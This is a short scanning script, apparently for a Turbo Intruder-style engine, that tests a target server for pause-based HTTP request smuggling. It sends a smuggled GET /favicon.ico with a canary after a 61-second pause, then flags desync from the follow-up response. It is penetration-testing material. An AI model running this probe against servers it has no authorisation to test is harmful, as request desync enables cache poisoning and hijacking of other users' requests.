// Pause-based desync (HTTP Request Smuggler): target.req (no %s, with a Content-Length header) is sent with a smuggled GET /favicon.ico as body, held back 61 s or until the server answers, then target.req again on the same connection; keeps that follow-up when it shows the smuggled response.
fn queue_requests(target, wordlists) {
    if !target.req.contains("Content-Length: ") { throw "smuggle-pause: target.req needs a Content-Length header"; }
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 1, requests_per_connection: 100, pipeline: false, max_retries_per_request: 0 });
    let canary = "wrtz" + randstr(8);
    engine.set_state("canary", canary);
    engine.set_state("usable", false);
    let smuggled = "GET /favicon.ico?" + canary + "=1 HTTP/1.1\r\nX: Y";
    let head = target.req.sub_string(0, target.req.index_of("\r\n\r\n") + 4);
    let before = 0 - smuggled.len();
    engine.queue(target.req, (), #{ label: "baseline" });
    // The body goes out after the pause, which ends early when the server answers the headers.
    engine.queue(head + smuggled, (), #{ label: "paused", pause_before: before, pause_time: 61000 });
    engine.queue(target.req, (), #{ label: "follow-up" });
}
fn handle_response(req, interesting) {
    let engine = req.engine;
    if req.label == "baseline" {
        engine.set_state("status", req.status);
        engine.set_state("image", req.response.contains("ype: image/"));
    } else if req.label == "paused" {
        engine.set_state("usable", req.status != 0 && !req.response.to_lower().contains("connection: close"));
    } else if req.status != 0 && engine.state("usable") {
        let response = req.response;
        if response.contains(engine.state("canary")) {
            req.label = "Pause-based desync - reflect";
        } else if response.contains("ype: image/") && !engine.state("image") {
            req.label = "Pause-based desync - expected-response";
        } else if req.status != engine.state("status") {
            req.label = "Pause-based desync - status";
        } else {
            return;
        }
        table.add(req);
    }
}
